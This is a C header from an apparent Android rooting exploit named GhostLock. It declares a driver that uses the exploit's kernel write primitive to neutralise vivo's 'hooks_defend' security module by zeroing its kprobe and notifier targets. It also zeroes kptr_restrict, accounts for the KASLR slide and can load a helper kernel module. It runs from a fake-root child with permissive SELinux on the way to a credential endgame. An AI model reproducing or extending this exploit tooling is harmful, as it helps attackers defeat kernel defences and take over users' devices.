/* GhostLock — shared vivo hooks_defend neutralisation driver.
 *
 * Route-neutral orchestration around the guard planner in hooks_defend.c:
 * the rooted child checks the auto gate, discovers the guard's kprobe/notifier
 * targets through BTF+BPF, and sends them over st_fd/go_fd; the parent (which
 * owns the exploit's write primitive) executes each zero write through
 * struct kernel_write_primitive and acknowledges.  The child verifies every
 * target by BPF readback and retries nonzero ones up to three rounds.
 */
#ifndef GHOSTLOCK_GUARD_DRIVER_H
#define GHOSTLOCK_GUARD_DRIVER_H

#include <stddef.h>
#include <stdint.h>

#include "guard/hooks_defend.h"
#include "support/kernel_write.h"

#ifdef __cplusplus
extern "C" {
#endif

/* Log sink: one line per call, without a trailing newline.  NULL discards. */
typedef void (*guard_driver_log_fn)(void *opaque, const char *line);

/* Parent-side endgame-neutral gate.  Resolve Auto/On/Off before choosing the
 * credential endgame, so an armed guard can select a guard-capable endgame or
 * fail closed instead of being silently skipped by a path without a rooted
 * child.  Mode values match config::GuardNeutraliseMode. */
enum guard_stage_mode {
    GUARD_STAGE_MODE_AUTO = 0,
    GUARD_STAGE_MODE_ON = 1,
    GUARD_STAGE_MODE_OFF = 2,
};

/* Returns 1 when neutralisation must run, 0 when the gate skipped it, -1 on
 * an invalid mode.  Auto reads /proc/modules and /sys/module/<name> in the
 * calling (shell-domain) process. */
int guard_stage_parent_resolve(int mode, const char *module_name,
                               const char *mode_label,
                               guard_driver_log_fn log, void *log_opaque);

struct guard_driver_child_config {
    const char *module_name;   /* struct module name, normally "hooks_defend" */
    unsigned options;          /* HD_OPT_* */
    int auto_mode;             /* recheck bsp_security attrs; SKIP if unarmed */
    /* Optional directory holding vgo-helper-<kmi>.ko.  When present, the
     * parent clears only the load-gate targets through the exploit write
     * primitive and this module zeroes the remaining open-path targets from
     * kernel space; absent/unavailable falls back to all primitive writes. */
    const char *helper_dir;
    guard_driver_log_fn log;
    void *log_opaque;
};

struct guard_driver_parent_config {
    /* Link-time VA of kernel.symbols.kptr_restrict; 0 = absent.  The parent
     * writes (kptr_restrict + slide) zero when the child reports NEED_KPTR. */
    uint64_t kptr_restrict;
    uint64_t slide;
    /* 1 when slide was derived for this boot.  A legitimate slide can be 0
     * (KASLR offset 0 on a 2 MiB-aligned load, e.g. issue #86), so the value
     * alone cannot say whether it is known. */
    int slide_known;
    /* 1 when kptr_restrict is already the exact runtime target (a direct-map
     * alias, as GhostLock's attack_write needs); 0 adds slide to a link-time VA
     * (the timer's stage_write path). */
    int kptr_direct;
    guard_driver_log_fn log;
    void *log_opaque;
};

/* Child side (fake-root, full caps, permissive SELinux).  Discovers the
 * targets, drives the parent's zero writes and verifies the readback.  Returns
 * 0 on neutralised or auto-skipped, -1 on failure. */
int guard_driver_child_run(int st_fd, int go_fd,
                           const struct guard_driver_child_config *cfg);

/* Parent side (owner of the write primitive).  Handles SKIP, NEED_KPTR,
 * PLAN/RETRY and DONE messages; every write goes through prim->write_zero.
 * Returns 0 on a clean DONE or SKIP, -1 otherwise. */
int guard_driver_parent_run(int st_fd, int go_fd,
                            const struct guard_driver_parent_config *cfg,
                            const struct kernel_write_primitive *prim);

#ifdef __cplusplus
}
#endif

#endif
